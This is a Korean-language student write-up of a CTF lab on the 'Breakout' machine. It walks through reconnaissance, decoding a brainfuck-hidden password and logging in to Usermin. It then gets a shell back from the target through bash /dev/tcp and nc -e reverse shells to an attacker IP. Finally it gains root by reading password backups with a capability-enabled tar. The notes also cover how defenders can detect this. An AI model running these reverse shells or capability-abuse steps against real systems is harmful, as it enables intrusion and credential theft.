# 2026-12-23 (수) · CTF 권한 상승(capability) · Breakout 머신

> 보안 인프라 운영 관리 4주차 Day3 — CTF 분석. TryHackMe **Breakout** 머신을 정찰부터 루트 플래그까지. 핵심 주제는 **리눅스 capability를 이용한 권한 상승**.

**환경**: 공격자(칼리) `192.168.56.71` / 타겟(Breakout) `192.168.56.107`

---

## 1. 명령어 정리

### 1-1. 정찰 (CTF 보편 수순)
| 명령어 | 의미 |
|---|---|
| `nmap -sn 192.168.56.0/24` | 호스트 발견(핑 스캔) — 살아있는 IP 찾기 |
| `nmap -A -p- 192.168.56.107` | 어그레시브 스캔(-A = 버전+OS+스크립트), 전체 포트(-p-) |
| `nmap -sV -v ...` | 서비스 버전 + 자세히(-v) |
| `dirb http://사이트:포트` | 그 웹과 연결된 디렉터리·파일 탐색 |
| `enum4linux 192.168.56.107` | 삼바(SMB) 프로토콜 관련 정보 열거 |
| `nc -lvnp 5555` | 리스닝 모드(-l), 자세히(-v), DNS 조회 안 함(-n), 지정 포트(-p) |

### 1-2. 리버스 셸 (어제와 다른 방식)
| 방식 | 명령어 |
|---|---|
| nc 사용 (어제) | `nc -e /bin/bash 공격자IP 5555` |
| **bash 내장 (오늘)** | `bash -i >& /dev/tcp/192.168.56.71/5555 0>&1` |
| TTY 업그레이드 | `python3 -c "import pty; pty.spawn('/bin/bash')"` |

- `bash -i` = 대화형 셸, `>& /dev/tcp/IP/포트` = 입출력을 네트워크 소켓으로, `0>&1` = 입력도 같은 곳으로. nc가 없어도 bash만으로 리버스 셸이 됨.

### 1-3. 권한 상승 점검 (3종 세트)
| 명령어 | 무엇을 보나 |
|---|---|
| `find / -perm -4000 -type f 2>/dev/null` | SUID 파일 |
| `sudo -l` | 현재 유저가 sudo로 할 수 있는 것 (Breakout은 sudo 자체가 없었음) |
| `getcap -r / 2>/dev/null` | **capability**가 걸린 파일 (SUID로 안 잡히는 권한 상승 경로) |

### 1-4. capability tar 악용
| 명령어 | 의미 |
|---|---|
| `./tar cvf 아카이브 대상파일` | 묶기(c=create, v=verbose, f=파일명 지정) |
| `./tar xvf 아카이브` | 풀기(x=extract) |
| `./tar tvf 아카이브` | 목록만 보기(t=list) — 풀기 전 확인용 |
| `setcap 'cap_xxx=+ep' 파일` / `getcap 파일` | capability 설정 / 확인 |

---

## 2. 어려운 부분 (이번에 새로 이해가 필요했던 것)

### 2-1. capability가 뭔지 — SUID와 뭐가 다른가
처음엔 "SUID 아니면 권한 상승 못 하는 거 아닌가?" 싶었음.
→ **SUID는 "전부 아니면 전무"**(실행하면 root 권한 통째로). **capability는 root 권한을 잘게 쪼개서 필요한 조각만** 주는 것. 그래서 `find -perm -4000`(SUID)로는 안 잡히고, **`getcap`으로 따로 찾아야** 함. 이걸 몰라서 "SUID도 없는데 어떻게 올라가지?"에서 막힐 수 있었음.

### 2-2. tar로 어떻게 "권한을 우회해서 읽는가"
`cat .old_pass.bak` → `Permission denied`(일반 유저는 못 읽음). 그런데 tar로는 읽힘.
→ tar에 **`cap_dac_read_search`** 가 있으면, tar가 파일을 **아카이브에 담는 과정에서 권한 검사를 무시하고 읽음**. 그래서 root 전용 파일을 tar로 떠서 내 홈에 풀면 내용이 보임. "직접 cat은 안 되지만, 권한 가진 도구로 복사해오면 읽힌다"는 발상.

### 2-3. Webmin(10000) vs Usermin(20000)
10000 포트 Webmin에 로그인 시도 → **Login failed**. 같은 자격증명으로 20000 Usermin은 성공.
→ **Webmin = 시스템 관리자용**, **Usermin = 일반 사용자용**(메일·파일 등). 얻은 자격증명이 Usermin 계정 것이라, 포트를 바꿔서 로그인해야 했음. 둘이 비슷하게 생겨서 헷갈리기 쉬움.

### 2-4. su 비밀번호의 특수문자
`.old_pass.bak`의 비번에 `Ø`·`(`·`~` 등 특수문자가 섞여 손으로 치면 틀리기 쉬움.
→ **복사-붙여넣기**로 입력(터미널 Paste). 공격 중엔 오타 하나로 셸을 잃을 수 있어 복붙이 안전.

---

## 3. 내용 정리

### 3-1. CTF 보편 수순 (정찰 방법론)
1. `nmap -sn`으로 **살아있는 호스트** 찾기
2. `nmap -A -p-`로 대상의 **열린 포트·서비스·OS** 파악
3. 웹이 있으면 `dirb`로 **숨은 디렉터리**, SMB가 있으면 `enum4linux`로 **공유·사용자** 열거
4. 단서(자격증명·취약점) 확보 → 셸 획득 → 권한 상승 → 플래그

### 3-2. 리버스 셸 두 가지 방식
- `nc -e /bin/bash IP 포트`: nc에 `-e` 옵션이 있을 때(요즘 nc는 막힌 경우 많음)
- `bash -i >& /dev/tcp/IP/포트 0>&1`: **bash의 `/dev/tcp` 내장 기능**. nc가 없거나 `-e`가 막혀도 됨. 공격자는 `nc -lvnp 포트`로 받기만 하면 됨.
- 공통: 피해자가 공격자에게 **나가는 연결**을 걸어 방화벽(아웃바운드 느슨)을 통과.

### 3-3. 권한 상승 확인 3종
- `find / -perm -4000`: SUID
- `sudo -l`: sudo 권한 (Breakout처럼 sudo가 아예 없는 경우도 있음)
- `getcap -r /`: **capability** — SUID만 보면 놓치는 경로. 셋 다 봐야 함.

### 3-4. 🔑 Capability (오늘의 핵심)
리눅스가 root의 전능한 권한을 **약 40여 개 조각으로 나눈 것**. 프로그램에 딱 필요한 권한만 줘서 보안을 높이려는 설계인데, **과하게 주면 권한 상승 통로**가 됨.

| capability | 할 수 있는 것 |
|---|---|
| `cap_dac_read_search` | **파일 읽기 권한 검사를 우회** (= 모든 파일 읽기). ← 오늘 tar가 가진 것 |
| `cap_dac_override` | 읽기·쓰기 권한 전부 우회 |
| `cap_setuid` | 프로세스 UID 변경 (직접 root 되기) |
| `cap_net_bind_service` | 1024 미만 특권 포트 바인드 |
| `cap_net_raw` | raw 소켓 사용 (ping 등) |

- 표기 `cap_dac_read_search=ep`: **e**(effective, 실제 적용) + **p**(permitted, 허용). `=ep`면 바로 효력 발생.
- **악용 원리**: `/home/cyber/tar`에 `cap_dac_read_search=ep`가 있음 → tar가 파일을 읽을 때 권한을 무시 → `cat`으로 못 읽는 root 전용 `.old_pass.bak`를 **tar로 아카이빙 → 내 홈에 풀기**로 읽어냄.
- **GTFOBins**: "이 바이너리에 SUID/capability가 있으면 이렇게 악용" 정리 사이트. tar도 단골.

**진단/관제 관점**: 진단 시 `getcap -r /`로 **비표준 위치(/home 등)의 capability 바이너리**를 점검. `tar`·`python`·`perl` 같은 범용 도구에 capability가 붙어 있으면 취약. 관제 시엔 그런 바이너리로 민감 파일(`/var/backups`, `/etc/shadow`)에 접근하는 행위가 신호.

### 3-5. brainfuck (난독화 언어)
웹 소스 주석에 숨은 자격증명이 **brainfuck**으로 인코딩돼 있었음(`+`, `>`, `<`, `.`, `-` 기호 덩어리). dcode.fr 같은 도구로 디코딩 → cyber 비번(`.2uqPEfj3D<P'a-3`).
→ 어제 base64·XOR에 이어, "자격증명을 인코딩/난독화로 감춰둔다"는 패턴. **생김새(기호 덩어리)로 brainfuck임을 알아보는 눈**이 핵심.

### 3-6. 웹 소스 보기 = 기본 정찰
`view-source:` 또는 `Ctrl+U`로 HTML 소스를 보면, **주석(`<!-- -->`)에 개발자가 남긴 단서**가 종종 있음. Breakout도 주석에 *"it's safe to share with you my access. Its encrypted :)"* + brainfuck이 있었음. → 진단 시 "소스 주석에 민감정보 노출" 점검 항목.

---

## 4. 🚪 Breakout 머신 전체 공략 (워크스루)

### 1단계 — 정찰
1. `nmap -sn`으로 `.107` 발견 → `nmap -A -p-`로 포트 확인: **139·445(Samba)**, **10000(Webmin)**, **20000(Usermin)**, 80(웹)
2. `dirb`로 10000·20000 탐색(robots.txt 등), `enum4linux`로 SMB 열거

### 2단계 — 자격증명 획득 (Crypto/난독화)
3. 웹 소스 보기 → 주석(501-504줄)에 숨은 메시지 + **brainfuck 암호문**
4. dcode.fr로 brainfuck 디코딩 → cyber 계정 비밀번호

### 3단계 — 셸 획득
5. **Webmin(10000) 로그인 실패** → **Usermin(20000) 로그인 성공** (cyber 계정)
6. Usermin 내장 기능으로 리버스 셸 실행:
   `bash -i >& /dev/tcp/192.168.56.71/5555 0>&1`
7. 칼리 `nc -lvnp 5555`에 **cyber 셸** 연결 → `python3 pty.spawn`으로 TTY 업그레이드
8. `cat user.txt` → **`3mp!r3{You_Manage_To_Break_To_My_Secure_Access}`** 🚩

### 4단계 — 권한 상승 (capability)
9. `sudo -l`(sudo 없음), `find -perm -4000`(SUID 평범) → **`getcap -r /`** 실행
10. 발견: **`/home/cyber/tar cap_dac_read_search=ep`** (root 소유 tar에 파일 읽기 우회 권한)
11. `cat /var/backups/.old_pass.bak` → Permission denied (일반 유저 불가)
12. tar로 우회:
    `./tar cvf backup_old /var/backups/.old_pass.bak` (묶기) → `./tar xvf backup_old` (풀기)
13. `cat var/backups/.old_pass.bak` → **root 비밀번호**(평문)

### 5단계 — root & 플래그
14. `su root` + 비번(복붙) → `id` = **uid=0(root)**
15. `cd /root` → `cat rOOt.txt` → **`3mp!r3{You_Manage_To_BreakOut_From_My_System_Congratulation}`** 🚩
    (제작: Icex64 & Empire Cybersecurity)

> **두 취약점이 겹쳐서 뚫림**: ① tar에 과한 capability(`cap_dac_read_search`) ② root 비밀번호가 백업 파일에 평문 저장. 하나만 막았어도 못 올라갔음.

---

## 5. 어제(Earth)와 비교 — 권한 상승 루트
| | Earth (12/22) | Breakout (12/23) |
|---|---|---|
| 자격증명 은닉 | XOR 암호 (known-plaintext) | brainfuck 난독화 |
| 침투 경로 | 웹 admin RCE → 리버스 셸 | Usermin 로그인 → 리버스 셸 |
| 리버스 셸 | `nc -e` (base64 우회) | `bash -i >& /dev/tcp` |
| 권한 상승 | **SUID** 바이너리(reset_root) + ltrace | **capability** tar(cap_dac_read_search) |

→ 권한 상승의 두 축인 **SUID**와 **capability**를 이틀에 걸쳐 하나씩 익힘. 다음에 머신 만나면 `find -perm -4000`과 `getcap -r /`를 **둘 다** 돌리는 습관을 들이면 됨.
